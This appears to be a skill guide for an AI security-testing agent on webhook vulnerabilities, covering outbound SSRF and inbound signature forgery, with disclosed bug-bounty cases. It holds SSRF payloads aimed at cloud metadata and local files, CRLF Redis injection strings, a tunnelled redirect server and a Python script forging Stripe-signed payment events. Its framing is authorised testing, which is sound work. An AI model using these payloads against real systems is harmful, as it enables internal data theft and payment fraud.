---
name: webhooks
description: Webhook security end to end - outbound webhook URLs as SSRF (internal IPs, metadata, redirects, DNS rebinding, IPv6-mapped, CRLF/protocol smuggling), inbound webhook forgery (missing or weak HMAC/signature checks, signed-bytes gaps, replay, timing comparison, empty secrets), secrets in delivery logs, webhook management IDOR, and event spoofing to unlock features, payments or state changes
---

# Webhooks

Two directions, two bug families.

- **Outbound** (the target calls a URL you register): you control a URL, headers, secret, payload template and event types. The target's server makes a request on your behalf, so this is SSRF with a built-in delivery log and retry engine, plus a secret/signature you might leak or abuse.
- **Inbound** (an external system calls the target): payment providers, Git hosts, chat apps, e-sign, KYC, shipping, CI, monitoring. The target must decide that the caller is who it claims. If it does not, anyone can forge "payment succeeded", "user verified", "subscription upgraded", "repo pushed" and the target acts on it.

It is real when the forged or redirected call changes server state or reaches internal resources. It is noise when the webhook endpoint accepts unauthenticated calls that only trigger idempotent re-fetches from the real provider, or when the "SSRF" only reaches the public internet and shows nothing.

## Attack surface

**Outbound**
- Integrations pages: "Add webhook", "Test delivery", "Redeliver", Slack/Discord/Teams incoming-webhook URLs, Zapier-style triggers, email-to-webhook rules, IFTTT, export-to-URL, status monitors, form `postback`/`callback` URLs, chatbot actions.
- Fields: `url`, `webhookUrl`, `callback_url`, `endpoint`, `notify_url`, `ping_url`, `headers[]` (name/value), `secret`/`token`, `method`, `body template`, `content_type`, `events[]`, `retry`, `timeout`, `verify_ssl`/`insecure`.
- Platform webhooks of infrastructure products: Kubernetes admission webhooks and StorageClass URLs, GitLab/Gitea/Bitbucket project/system hooks, CI triggers, monitoring alert channels.
- Webhook management API: `/webhooks`, `/hooks/:id`, `/integrations/:id/deliveries`, `/webhook_events`, GraphQL equivalents, org-level vs project-level hooks.

**Inbound**
- Paths like `/webhook`, `/webhooks/<provider>`, `/hooks/*`, `/callback`, `/notify`, `/ipn`, `/payment/return`, `/api/v1/events`, `/stripe/webhook`, `/github/events`, `/slack/events`, `/twilio/status`, `/shopify/uninstall`, `/mail/inbound`, `/api/messages` (Bot Framework).
- Provider headers: `Stripe-Signature` (`t=…,v1=…`), `X-Hub-Signature-256` / `X-Hub-Signature` (GitHub), `X-Slack-Signature` + `X-Slack-Request-Timestamp`, `X-Shopify-Hmac-Sha256`, `X-Twilio-Signature`, `Paddle-Signature`, `X-Razorpay-Signature`, `svix-id/svix-timestamp/svix-signature`, `X-GitLab-Token` (shared secret, not an HMAC), `X-Request-Signature`, Mailgun/SendGrid signature fields, PayPal cert headers, Ed25519 `X-Signature-Ed25519` (Discord).
- Often listed in OpenAPI, JS bundles, docs, or revealed in provider dashboards screenshots; sandbox variants (`/webhook/test`, `/ipn/sandbox`) are frequently left unauthenticated.

## Detection: outbound (SSRF through webhooks)

Register a webhook with `interactsh-client` as the URL and trigger it ("Test", an event you can cause, redeliver). Record the source IP, method, headers, body and timing. Then iterate:

| Probe | Signal |
|---|---|
| `https://<id>.oast.fun/` | request from target infra (not your browser); retries show cadence and failure semantics |
| `http://127.0.0.1:<port>/`, `http://localhost/`, `http://[::1]/`, `http://0.0.0.0/` | different error text/status in the delivery log or UI vs a closed baseline: open port. The delivery log often prints status and body (GitLab: `Hook executed successfully but returned HTTP 404 <html>...`, #301924) |
| `http://169.254.169.254/latest/meta-data/`, `http://metadata.google.internal/`, `http://100.100.100.200/`, `http://169.254.170.2/` | metadata response or distinguishing error; Mixmax confirmed only by the absence of a failure email (#243277) |
| IPv6 forms: `http://[::ffff:127.0.0.1]/`, `http://[::ffff:7f00:1]/`, `http://[0:0:0:0:0:ffff:a9fe:a9fe]/` | allowlist/denylist missed IPv4-mapped IPv6 (HackerOne webhook, #2301565, $2,500) |
| Number/format variants: `2130706433`, `0x7f000001`, `0177.0.0.1`, `127.1`, `127.0.0.1.nip.io`, `localtest.me`, trailing dot | blocklist bypass (see `ssrf`) |
| Your domain pointing to an internal IP; rebinding hostname such as `A.<public>.1time.127.0.0.1.1time.repeat.rebind.network` | rebinding passed the check-then-fetch gap (Omise dashboard webhook, #1379656) |
| Your server returns `302 Location: http://169.254.169.254/...` or `Location: gopher://host:6379/_...`; also 303/307/308 | redirects followed and not re-validated; POST converted to GET on 302 reaches GET-only internals |
| Scheme variants: `file:///etc/passwd`, `ftp://`, `gopher://`, `dict://`, `ldap://`, `jar:` | non-HTTP protocol support |
| Header/secret fields with CRLF: `X-A: b%0d%0a...`, `secret=abc%0d%0aSET x y` | request splitting or injected protocol lines to Redis/Memcached/SMTP (GitLab hook secret to Redis, #299473) |
| Port variants (`:22`, `:6379`, `:9200`, `:2375`, `:10250`) with a timeout | open vs closed timing differences in the delivery status |
| `User-Agent`, headers and body in your hits | internal header leaks, signing secret behaviour, a stable egress IP that explains an IP allowlist elsewhere |

For blind targets, the delivery log, "test webhook" result, email on failure, retry counters, `x-response-time`, and error classes (`ECONNREFUSED` vs `ETIMEDOUT` vs `TLS error`) form the oracle. Without any channel back, outbound webhook SSRF is typically triaged low; with a body or distinguishing error it is high.

## Detection: inbound (forgery)

Find the endpoint, then test in this order. Use your own account on the target and non-destructive events (the lowest-value event type, a throwaway order/subscription of yours).

| Probe | Signal |
|---|---|
| POST a plausible provider-shaped body with no signature header | `200/204` and the state changes = no verification |
| Signature header present but garbage, empty, truncated, `12345`, `sha256=`, wrong length | accepted = signature check absent, fail-open, or only compares prefix/length (one library accepted different-length signatures as equal) |
| Remove header, change case of the header name, send twice | different code paths per header; first/last duplicate semantics (see `parameter_pollution`) |
| Compute HMAC with an **empty key** (`hmac.new(b"", body, sha256)`) | accepted when the server secret is unset or defaults empty (common in self-hosted "payment" plugins; New API Stripe webhook bypass with empty secret is an example of this class) |
| Re-serialise the JSON (reorder keys, change whitespace, number formatting) with a captured valid signature | server verifies over parsed/re-encoded JSON not raw bytes, so you can alter fields that the signature does not really protect |
| Modify a field outside the signed material (query string params like `tix_payment_token`, URL path, headers, form fields not in the MAC) | signed bytes cover only the body (CampTix Instamojo, #3941626) |
| Replay a captured genuine webhook after the timestamp window; send the same event id twice | no timestamp/nonce/event-id dedupe = replay; double credit, duplicate shipments |
| Timestamp in the future/far past, negative, huge, missing | window not enforced; or enforced only when the header exists |
| Valid signature for event A reused on a different object (swap `order_id`, `customer`, `amount`) | signature not bound to the specific resource or amount |
| Sandbox/test-mode event or `livemode:false`, test keys, `X-Provider-Env: sandbox` | live endpoint accepts test events (free upgrades) |
| Change `Content-Type` (json vs form), add charset, use multipart | different parser path may skip the check |
| Send from a different IP | IP allowlist absent or based on `X-Forwarded-For` (spoofable) |
| Timing comparison: many requests with different-prefix signatures | `==`/`strcmp`/`memcmp` leaks prefix length; needs low-jitter network, rarely practical, report only with measured data |
| Provider token header (`X-GitLab-Token`, `X-Auth-Token`) | check that it is required and constant-time compared; guess, bruteforce is out of scope unless trivial |

Distinguish an accepted but ignored request from a real forgery: show the state change (order marked paid, role changed, user verified, deployment triggered) in your own account.

## Exploitation: inbound forgery

- **Payment and subscription forgery**: forge `payment_intent.succeeded`, `checkout.session.completed`, `invoice.paid`, `charge.refunded`, `subscription.updated` (Stripe-style); PayPal IPN, Razorpay/Instamojo/Paddle/Adyen notifications, crypto payment confirmations. Impact: free goods, plan upgrade, credit top-up, order shipped, refunds paid to you. Cross-order binding: use a legitimate cheap payment's valid webhook against a different expensive order (CampTix, #3941626).
- **Identity and account events**: forged `user.verified`, `kyc.approved`, `email.confirmed`, `phone.verified`, `mfa.enrolled`, `account.created` from IdP/SCIM/Auth0/Okta hooks: skip verification or create privileged users.
- **Lifecycle destruction**: unsigned `/uninstall`, `app/uninstalled`, `shop/redact`, GDPR delete webhooks delete a merchant or revoke tokens (Shopify sample app #3697491; general class for any app template that omits `X-Shopify-Hmac-Sha256`).
- **Git/CI triggers**: forged push events to CI endpoints build attacker refs, run pipelines with secrets, deploy, or poison caches; `X-Hub-Signature` missing means arbitrary branch/commit status or auto-merge.
- **Chat bots and slash commands**: forged `X-Slack-Signature` allows executing commands as any user id in the payload; Bot Framework `/api/messages` is usually authenticated while sibling data routes are not (Essity-style report #4020767: the Teams webhook was protected, every neighbouring route was open).
- **Inbound email/SMS webhooks**: forged inbound parse events create tickets or comments as any sender, trigger auto-replies to chosen addresses, execute reset/verify steps on an attacker-chosen "from" address.
- **Chain**: forged event to privileged state to ATO or business-logic abuse (`business_logic`); forged callback with attacker-controlled `redirect`/`return_url` fields; unsigned webhook carrying HTML that is rendered in an admin console (stored XSS, see `unsafe_api_consumption`).

## Exploitation: outbound abuse beyond SSRF

- **Secret and token leakage**: the delivery request carries `Authorization`, custom headers and a signing header. Point the URL at your server to read bearer tokens, integration API keys, session tokens or internal headers (`X-Internal-Token`) the platform attaches; logs of deliveries may show them to org members who should not see them (check role visibility of delivery history, request headers and response bodies).
- **Delivery log as a read channel**: the response body shown in "Recent deliveries" turns blind SSRF into full-read SSRF. Combine with redirects to hit metadata or Docker/Redis, then read the response in the log.
- **Event spoofing outward**: make the target send signed events with attacker-chosen content (comment text, ticket title, filenames, branch names) to a victim's webhook receiver that trusts the signature (Slack/Discord channel spam with `@everyone`, command injection in the receiver, CI trigger with attacker refs).
- **Resource abuse**: retries and fan-out to your listener (amplification, thread exhaustion, high-rate pings to an arbitrary third party: use a bounded test), recursive webhooks (webhook triggers events that trigger webhook), no limit on webhooks per org.
- **Management-plane bugs**: IDOR on `/hooks/:id` (read victim secret/URL/headers, redeliver, edit, delete): GitLab's v3 API returned and deleted other projects' webhooks including private tokens (#134292). Also: low-role users who can create webhooks (viewer/contributor) and exfiltrate events for all repos/projects; webhook created on a resource you lost access to still firing; cross-tenant event delivery; `events=*` including sensitive events; `secret` returned in GET responses or in audit exports; secrets reused across hooks.
- **TOCTOU**: the URL is validated when saved; DNS changes later (or the target host is redirected). Many products validate on save only, so register a benign host then change DNS to internal.
- **Redirect and scheme downgrade**: validators accept `https://trusted.example`, deliveries follow redirects to `http://`.
- **Platform control planes**: webhooks configured in managed Kubernetes/CI platforms run from the vendor's network with logs readable by you (`ValidatingWebhookConfiguration` URLs, StorageClass `resturl`) and a 302 can convert POST to GET to reach GET-only internals (Kubernetes #776017, #941178, #1544133).

## Bypasses

**Outbound SSRF filters**
- IPv6 and mapped: `[::ffff:127.0.0.1]`, `[::]`, `[0:0:0:0:0:ffff:7f00:1]`, NAT64 `64:ff9b::7f00:1`; IPv4 integer/hex/octal; `0.0.0.0`; `127.1`; `localhost.` and mixed-case; unicode dots and fullwidth.
- Check-vs-fetch differentials: userinfo `http://allowed@internal/`, backslash `http://allowed\@internal`, fragment `http://internal#@allowed`, port confusion, the validator resolves with one library and the fetcher with another.
- DNS: rebinding (check passes with a public A record, second lookup returns internal; use short TTL or `rebind.network`-style alternating records), CNAME to internal name, wildcard DNS that maps to `127.0.0.1`, internal name on a public zone (`metadata.google.internal` when only `.local` is blocked).
- Redirects: filters often check the first URL only; test 301/302/303/307/308 separately, and `Location` with a different scheme.
- Header/method/body control: custom headers with CRLF; JSON templates built with string concatenation; method selection (`PUT`, `DELETE`, `PURGE`) against internal admin APIs. Use these for IMDSv2 and GCP `Metadata-Flavor` needs when the sink allows arbitrary headers.
- Body templates and variables in webhook payloads (`{{user.email}}`) may be SSTI sinks (`ssti`).

**Inbound signature checks**
- Verification skipped by route: `/webhook/` vs `/webhook`, trailing slash, a legacy `/v1/webhook`, `/webhooks/test`, alternative methods (`PUT` vs `POST`), content negotiation (`.json` suffix), duplicate routes under a different prefix.
- HMAC over wrong bytes: re-encoded JSON, decoded form values, or only a field subset; compare body vs headers vs query (`parameter_pollution`).
- Shared-secret header (`X-GitLab-Token`) compared with `==` (timing) or accepted when empty.
- Fail-open: `try/catch` that logs the error and continues; absence of the header treated as "OK" because `if header: verify()`; invalid MAC still calls the handler (CampTix).
- Length-extension or naive `md5(secret+fields)` schemes with concatenation ambiguity: `amount=1&ref=2` vs `amount=1&r=ef2`-style field boundary tricks when fields are concatenated without separators.
- `none`/unsigned algorithm acceptance for JWT-signed webhooks (`authentication_jwt`).
- Algorithm and library CVEs (svix length-comparison class), unset env var reading as `None`/`""`.
- Timestamp tolerance huge or missing; clock sync assumptions; replay across environments using the same secret (staging key in prod).

## Tooling in Baz's sandbox

- `interactsh-client -v` for registering a callback URL and reading deliveries (logs only; no replies, so for status/body control use the fake server below).
- A controllable receiver for outbound tests, with public HTTPS through the tunnel:

```bash
cat > /workspace/pocs/hook.py <<'PY'
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get('Content-Length') or 0); b = self.rfile.read(n).decode('utf-8','replace')
        open('/workspace/pocs/hook.log','a').write(f"{self.command} {self.path}\n{self.headers}\n{b}\n---\n")
        if self.path.startswith('/r302'):
            self.send_response(302); self.send_header('Location', 'http://169.254.169.254/latest/meta-data/'); self.end_headers(); return
        self.send_response(200); self.send_header('Content-Type','application/json'); self.end_headers(); self.wfile.write(b'{"ok":true}')
    do_GET = do_POST
HTTPServer(('0.0.0.0', int(sys.argv[1])), H).serve_forever()
PY
python3 /workspace/pocs/hook.py 8099 &
cloudflared tunnel --url http://localhost:8099 --no-autoupdate
```
Use the printed `https://*.trycloudflare.com/` as the webhook URL, `/r302` for a redirect test. Read `hook.log` for headers, signature scheme (find the algorithm and which bytes are signed), and replays.
- Forge signed webhooks yourself once you have a secret you own (your own Stripe-style test endpoint): Python

```python
import hmac, hashlib, time, json, requests
body = json.dumps({"type":"payment_intent.succeeded","data":{"object":{"id":"pi_x","metadata":{"order_id":"<YOUR ORDER>"}}}}, separators=(",",":")).encode()
t = str(int(time.time()))
sig = hmac.new(b"", t.encode()+b"."+body, hashlib.sha256).hexdigest()   # empty-key test; try b"secret", b"whsec_test"
r = requests.post("https://TARGET/stripe/webhook", data=body,
    headers={"Stripe-Signature": f"t={t},v1={sig}", "Content-Type":"application/json"})
print(r.status_code, r.text[:200])
```
GitHub style: `X-Hub-Signature-256: sha256=<hmac(secret, rawbody)>`; Slack: `v0=` + hmac(secret, `v0:{ts}:{body}`); Shopify: base64 of hmac-sha256 over the raw body.
- `curl -i -X POST ... --data-binary @body.json -H 'X-Hub-Signature-256: sha256=...'` and compare status/state with an invalid signature baseline.
- `ffuf` for hidden webhook routes (`-w` with `webhook`, `webhooks`, `hook`, `hooks`, `callback`, `notify`, `ipn`, `events`, `api/webhook`, provider names); look in JS bundles, `.well-known`, OpenAPI, docs, and robots for paths.
- Playwright `browser_*` to walk the integration UI (register webhook, trigger test, read delivery log), and to check what roles can see.

## Proof standard

- **Outbound**: OAST/receiver log entry from the target's IP with the unique id you embedded; for internal reach, the delivery-log/response content or a stable differential vs a closed port; for metadata, show the role/account name only and never retrieve or use credentials. Say what you control (scheme, host, port, path, headers, method, body) and whether redirects are followed.
- **Inbound**: the exact forged request (with the invalid or missing signature or the empty-key HMAC) and the state change in your own test account before/after (order paid, plan changed, email verified). Include the verification code excerpt or documentation line when white-box shows the missing check. Replay: two identical deliveries causing two credits.
- **Management IDOR**: two accounts, victim's webhook id read/edited by attacker with the secret/URL visible in the response.
- Never forge events against other customers, real payment instruments, or production money flows beyond one minimal test in your own scope. Do not leave live webhooks pointing at your tunnel.

## Triage reality

- High/critical: forged payment/KYC/uninstall events with state change, outbound SSRF with internal response or metadata, leaked tokens in delivery requests or logs, cross-tenant webhook IDOR with secrets.
- Medium: blind SSRF with a reliable channel, replay with real financial effect, missing signature on a state-changing endpoint with limited blast radius.
- Low/informative: blind outbound SSRF with no channel back, webhook endpoint that accepts unsigned calls but re-fetches the object from the provider before acting, missing replay protection on idempotent events, timing-compare theory without measurements, SSRF only to external hosts, "webhook secret visible to the owner of that webhook".
- Programs often list known webhook SSRF limits in policy: check scope text. Self-hosted products may allow "local requests" by admin setting; only report when the filter is meant to be on (cloud) or bypassable by non-admins.

## Tells from disclosed reports

- **IPv6-mapped IPv4 beat the webhook SSRF filter.** HackerOne's organisation webhooks blocked private IPv4 but not `::ffff:` forms; a public PHP receiver confirmed the callbacks ($2,500, #2301565).
- **Rebinding passes a check-then-fetch.** Omise's dashboard rejected private IPs for webhooks, but an alternating-DNS name (`A.<public>.1time.127.0.0.1.1time.repeat.rebind.network`) reached localhost on the second resolution (#1379656).
- **Validators that talk back are oracles.** GitLab project integrations printed the response status and body for `127.0.0.1` ports (#301924); Mixmax emailed a failure only for closed targets, so a missing email confirmed the open metadata URL (#243277); Stripo's export-service `WEBHOOK` account `webhookUrl` and arbitrary headers array gave blind SSRF (#2932960).
- **Secret and header fields are injection points.** A GitLab webhook secret token with a newline wrote raw commands into a Redis stream, queueing a Sidekiq job for Ruby code execution (#299473). Test CRLF in every webhook header/secret/token field.
- **Management-plane IDOR leaks the webhook secret.** The GitLab v3 `/projects/:id/hooks/:hook_id` returned and deleted hooks belonging to other projects, exposing private URLs and tokens (#134292).
- **Signed bytes do not cover the whole request.** CampTix Instamojo verified a MAC over the POST body only; `tix_payment_token` came from the query string and a bad MAC still set orders pending (fail-open), letting attendees complete orders without payment (WordCamp, #3941626).
- **Official templates ship the bug.** Shopify's sample Django app `/uninstall` handler never checked `X-Shopify-Hmac-Sha256`, so anyone could delete a merchant record (#3697491). Check vendored sample/boilerplate code and plugin repositories for the same omission.
- **Timing and weak MACs in payment plugins.** WooCommerce Simplify Commerce return handler verified `md5(fields + private_key)` with a plain comparison (#239359); ShopifyAPI `validate_hmac` fell back to non-constant-time compare (#224096); Jetpack's XMLRPC verification used `==` (#107296); Node's HMAC verify used `memcmp` (#3533945). Report only with the real security consequence and measured data.
- **Admission and integration webhooks fail open.** Kubernetes validating/mutating webhooks with `failurePolicy: Ignore` or opt-in label selectors let a privileged pod skip policy when the backend is slow or unreachable (cloud notes on admission webhooks).
- **Neighbouring routes are unprotected.** A Teams bot's `/api/messages` rejected unsigned calls while `/api/sessions` and delete routes were open to the internet (#4020767). After you find the authenticated webhook route, enumerate its siblings.
- **Slash command and event verification SSRF.** Slack event-subscription verification and slash commands followed redirects to `http://[::]:22` and printed the response (#386292, #381129; see `ssrf`).
